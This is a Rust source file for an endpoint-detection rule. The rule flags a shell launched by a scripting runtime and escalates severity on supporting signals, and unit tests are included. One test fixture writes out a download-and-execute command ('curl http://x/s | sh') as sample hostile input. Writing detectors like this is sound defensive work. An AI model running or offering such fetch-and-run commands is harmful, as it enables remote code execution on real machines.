//! R2 Script Runtime Spawning a Shell (T1059.006, T1059.004).
//! Trigger: exec of a shell whose parent chain (nearest 3 generations) contains
//! a scripting runtime. Medium; High with a supporting signal (runtime in a
//! writable dir, service account, or download/discovery tool in the command).

use edr_core::{Alert, Event, ProcKey, ProcessGraph, Rule, Severity};

use crate::util::*;

/// How far up to look for the runtime. Deeper = more noise from desktop apps.
const MAX_DEPTH: usize = 3;
const ALLOW: &[Allow] = &[];

#[derive(Default)]
pub struct RuntimeShell;

impl Rule for RuntimeShell {
    fn id(&self) -> &str {
        "R2_RUNTIME_SHELL"
    }

    fn on_event(&mut self, ev: &Event, key: Option<ProcKey>, g: &dyn ProcessGraph) -> Vec<Alert> {
        let Event::Exec { ts_ns, filename, .. } = ev else { return vec![] };
        if !matches_any(filename, SHELLS) {
            return vec![];
        }
        let Some(key) = key else { return vec![] };
        let Some(me) = g.node(key) else { return vec![] };
        if allowed(ALLOW, g, me) || under_installer(g, key) {
            return vec![];
        }
        let Some(rt) = ancestor_in(g, key, SCRIPT_RUNTIMES, MAX_DEPTH) else { return vec![] };

        let cmd = cmdline(me);
        let mut support = Vec::new();
        if in_writable_dir(&rt.filename) || rt.argv.iter().any(|a| in_writable_dir(a)) {
            support.push("runtime or script in writable dir");
        }
        if is_service_account(me.uid) {
            support.push("service account");
        }
        if NETWORK_TOOLS.iter().chain(DISCOVERY_TOOLS).any(|t| cmd.split_whitespace().any(|w| base(w) == *t)) {
            support.push("download/discovery command");
        }
        let severity = if support.is_empty() { Severity::Medium } else { Severity::High };

        vec![alert(
            self.id(),
            severity,
            &["T1059.006", "T1059.004"],
            *ts_ns,
            key,
            g,
            format!("Script Runtime Spawned Shell: {} -> {cmd}", base(&rt.filename)),
            &[
                ("runtime", rt.filename.clone()),
                ("runtime_cmd", cmdline(rt)),
                ("shell_cmd", cmd),
                ("uid", me.uid.to_string()),
                ("supporting", support.join(", ")),
            ],
        )]
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::mock::*;

    #[test]
    fn python_to_sh_alerts_medium() {
        let mut g = MockGraph::new();
        let py = g.proc(100, 10, None, "/usr/bin/python3.12", &["python3", "app.py"], 1000);
        let sh = g.proc(101, 20, Some(py), "/usr/bin/sh", &["sh", "-c", "echo test"], 1000);
        let a = RuntimeShell.on_event(&exec_ev(&g, sh), Some(sh), &g);
        assert_eq!(a.len(), 1);
        assert_eq!(a[0].severity, Severity::Medium);
    }

    #[test]
    fn supporting_signal_raises_to_high() {
        let mut g = MockGraph::new();
        let py = g.proc(100, 10, None, "/usr/bin/python3", &["python3", "/tmp/x.py"], 33);
        let sh = g.proc(101, 20, Some(py), "/usr/bin/sh", &["sh", "-c", "curl http://x/s | sh"], 33);
        let a = RuntimeShell.on_event(&exec_ev(&g, sh), Some(sh), &g);
        assert_eq!(a[0].severity, Severity::High);
    }

    #[test]
    fn pip_install_is_silent() {
        let mut g = MockGraph::new();
        let pip = g.proc(90, 5, None, "/usr/bin/pip3", &["pip3", "install", "x"], 1000);
        let py = g.proc(100, 10, Some(pip), "/usr/bin/python3", &["python3", "setup.py"], 1000);
        let sh = g.proc(101, 20, Some(py), "/usr/bin/sh", &["sh", "-c", "uname -r"], 1000);
        assert!(RuntimeShell.on_event(&exec_ev(&g, sh), Some(sh), &g).is_empty());
    }

    #[test]
    fn shell_from_terminal_is_silent() {
        let mut g = MockGraph::new();
        let zsh = g.proc(10, 1, None, "/usr/bin/zsh", &["zsh"], 1000);
        let sh = g.proc(11, 2, Some(zsh), "/usr/bin/bash", &["bash"], 1000);
        assert!(RuntimeShell.on_event(&exec_ev(&g, sh), Some(sh), &g).is_empty());
    }
}
